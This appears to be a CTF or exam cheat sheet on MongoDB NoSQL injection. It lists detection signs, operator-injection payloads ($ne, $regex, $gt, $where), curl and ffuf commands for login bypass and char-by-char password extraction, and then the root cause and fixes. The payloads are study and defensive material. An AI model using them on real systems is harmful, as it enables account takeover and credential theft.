# NoSQL injection (MongoDB) (CWE-943)

**Signs**: Node/Express (`X-Powered-By: Express`), JSON login/search bodies, `_id` values like
`64f1c2…` (24 hex), errors mentioning `MongoError`, `$where`, `BSON`. `'` does nothing (no SQL).

## 1. Confirm
| Send (JSON body) | You see | Means |
|---|---|---|
| `{"username":"admin","password":"x"}` | "invalid" | baseline |
| `{"username":"admin","password":{"$ne":"x"}}` | logged in | operator injection → done |
| form body: `username=admin&password[$ne]=x` | logged in | same, through qs/body-parser |
| `{"username":{"$regex":"^a"},"password":{"$ne":""}}` | in / out depending on the regex | boolean oracle |
| search `q[$ne]=` / `{"q":{"$gt":""}}` | **all** rows | injected into a filter |

## 2. Exploit
```bash
curl -s $T/login -H 'Content-Type: application/json' -d '{"username":"admin","password":{"$ne":"x"}}'
curl -s $T/login -d 'username[$ne]=x&password[$ne]=x'                 # first user
```
Extract a field char by char with `$regex` (same idea as [oracles](../02-info-leak/oracles.md)):
`{"username":"admin","password":{"$regex":"^f"}}` → true/false →
`python scripts/leak/prefix_oracle.py $T/login --post 'username=admin&password[$regex]=^{}' --true-text Welcome --charset alnum`
(form body; the app must accept `x[$op]=` form syntax. Regex chars `{ } . * +` in a guess need `\`
escaping, so use `--charset alnum` and add the `flag{`-style characters by hand.)
Standard tool, ffuf one char per round (add the hit after `^`, run again; `cs.txt` = `printf '%s\n' {a..z} {A..Z} {0..9} > cs.txt`):
`ffuf -u $T/login -d 'username=admin&password[$regex]=^FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -w cs.txt -mr Welcome`
(more: [oracles → standard tools](../02-info-leak/oracles.md#exploit-with-standard-tools)).
`$where` (server-side JS): `{"$where":"this.password.match(/^f/)"}` or `'; sleep(3000); '` for time.

## Why it happens
The app passes a request object straight into a query (`db.users.findOne({user: req.body.user,
pass: req.body.pass})`). Body parsers turn `password[$ne]=x` / JSON into an **object**, so the
attacker sends a query operator instead of a string.

## Fix
Cast inputs to strings (`String(req.body.pass)`), validate with a schema, `mongo-sanitize` /
`sanitizeFilter`, never use `$where` with input.

**Explain it (exam)**: "NoSQL injection (CWE-943): the login passes the JSON `password` value to
MongoDB unchanged, so `{"$ne":"x"}` matches any password. Fix: type-check/cast inputs."
